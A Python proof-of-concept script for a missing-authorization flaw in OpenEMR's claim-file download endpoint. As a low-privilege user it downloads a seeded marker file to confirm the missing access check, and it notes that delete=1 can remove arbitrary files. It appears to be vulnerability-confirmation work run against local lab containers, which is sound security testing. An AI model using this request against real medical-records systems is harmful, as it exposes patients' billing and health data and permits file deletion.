#!/usr/bin/env python3
"""
CVE-2026-33918 - OpenEMR < 8.0.0.3 Claim File download missing authorization (read/confirm only)

interface/billing/get_claim_file.php requires ONLY a CSRF token - it has NO AclMain/acl check
(the fix adds the acct/eob|bill ACL). Any authenticated user (incl. a non-billing low-priv
account) can download x12 claim files by name, and with delete=1 even unlink arbitrary files.

Read/confirm only: seed a benign throwaway file in the site edi directory, then as the LOW-PRIV
user (no billing permission) download it through the endpoint and confirm the marker is
disclosed. The seed file is removed afterwards. No real claim data is read and delete=1 is
NEVER sent.

Run: AMENDER_PASSWORD=pass python3 data/pocs/synth_cve_2026_33918.py --target http://127.0.0.1:8085
"""
import argparse, os, sys, subprocess
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from _amender_lib import session_login, get_csrf

APP = {8085: "openemr-800src-app", 8081: "openemr-lab-704-openemr-1", 8083: "openemr-800-lab-openemr-1"}
WEBROOT = {8085: "/var/www/html", 8081: "/var/www/localhost/htdocs/openemr", 8083: "/var/www/localhost/htdocs/openemr"}
MARK = "AMNDR33918-CLAIM-SECRET"


def dexec(c, cmd):
    return subprocess.run(["docker", "exec", "-i", c, "sh", "-lc", cmd],
                          capture_output=True, text=True, timeout=60)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default="http://127.0.0.1:8085")
    ap.add_argument("--user", default="lowpriv")
    ap.add_argument("--password", default=os.environ.get("AMENDER_PASSWORD", "pass"))
    ap.add_argument("--site", default="default")
    ap.add_argument("--probe-file", dest="probe_file", default="")
    a, _ = ap.parse_known_args()
    port = int(a.target.rsplit(":", 1)[1].split("/")[0])
    c, w = APP[port], WEBROOT[port]
    edi = f"{w}/sites/{a.site}/documents/edi"
    fn = "AMNDR33918.txt"

    dexec(c, f"mkdir -p {edi} && printf '%s' '{MARK}' > {edi}/{fn}")
    try:
        sess = session_login(a.target, a.site, a.user, a.password)
        if sess is None:
            print("[-] login failed"); return 2
        tok = get_csrf(sess, a.target, a.site)
        r = sess.get(a.target + "/interface/billing/get_claim_file.php",
                     params={"site": a.site, "csrf_token_form": tok, "key": fn},
                     timeout=30, verify=False)
        body = r.text
        disclosed = MARK in body
        denied = any(m in body.lower() for m in ("not authori", "access denied", "login_screen"))
        print(f"[proof] low-priv '{a.user}' GET get_claim_file.php key={fn} -> http {r.status_code}, "
              f"marker_disclosed={disclosed}, acl_denied={denied}")
        if disclosed and not denied:
            print("[+] CVE-2026-33918 CONFIRMED - non-billing low-priv user downloaded a claim "
                  "file via an endpoint with no ACL check (CSRF-only).")
            return 0
        print(f"[-] not confirmed (head={body[:120]!r})"); return 2
    finally:
        dexec(c, f"rm -f {edi}/{fn}")


if __name__ == "__main__":
    sys.exit(main())
